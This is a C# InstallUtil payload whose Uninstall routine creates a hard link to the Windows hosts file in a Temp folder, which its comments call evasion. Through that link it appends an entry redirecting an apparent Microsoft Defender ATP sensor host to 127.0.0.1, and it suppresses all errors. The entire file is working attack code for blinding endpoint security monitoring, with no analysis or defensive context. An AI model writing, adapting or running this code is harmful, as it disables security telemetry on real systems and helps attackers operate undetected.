// payload_installutil.cs
// Refined: Create hard link + append malicious hosts entry

using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Configuration.Install;

[System.ComponentModel.RunInstaller(true)]
public class Payload : Installer
{
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern bool CreateHardLink(
        string lpFileName,              // New hard link name (hosts2)
        string lpExistingFileName,      // Existing file (hosts)
        IntPtr lpSecurityAttributes
    );

    private const string HostsPath = @"C:\Windows\System32\drivers\etc\hosts";
    private const string HostsLink = @"C:\Windows\Temp\links";
    private const string MaliciousEntry = "127.0.0.1 redbear96sensorapi.atp.azure.com";

    public override void Uninstall(System.Collections.IDictionary savedState)
    {
        try
        {
            bool hardLinkCreated = false;

            // Step 1: Try to create hard link (evasion preferred)
            if (!File.Exists(HostsLink))  // Avoid failure if hosts2 already exists
            {
                hardLinkCreated = CreateHardLink(HostsLink, HostsPath, IntPtr.Zero);
            }
            else
            {
                // If hosts2 exists, check if it's already a hard link to hosts
                // (Simple heuristic: compare file sizes and names)
                try
                {
                    FileInfo orig = new FileInfo(HostsPath);
                    FileInfo link = new FileInfo(HostsLink);
                    if (orig.Length == link.Length)
                    {
                        hardLinkCreated = true;  // Assume it's already linked
                    }
                }
                catch { }
            }

            // Step 2: Append the malicious entry
            string targetPath = hardLinkCreated ? HostsLink : HostsPath;

            // Ensure line ends with newline and avoid duplicates
            string entry = MaliciousEntry.Trim();
            if (!entry.EndsWith("\n")) entry += "\r\n";

            // Read current content to avoid adding duplicate
            string currentContent = File.ReadAllText(targetPath);
            if (!currentContent.Contains("redbear96sensorapi.atp.azure.com"))
            {
                File.AppendAllText(targetPath, entry);
            }
        }
        catch
        {
            // Silent failure - common in LOLBin payloads
        }
    }

    public override void Install(System.Collections.IDictionary stateSaver)
    {
        // Left empty - Uninstall is preferred trigger
    }
}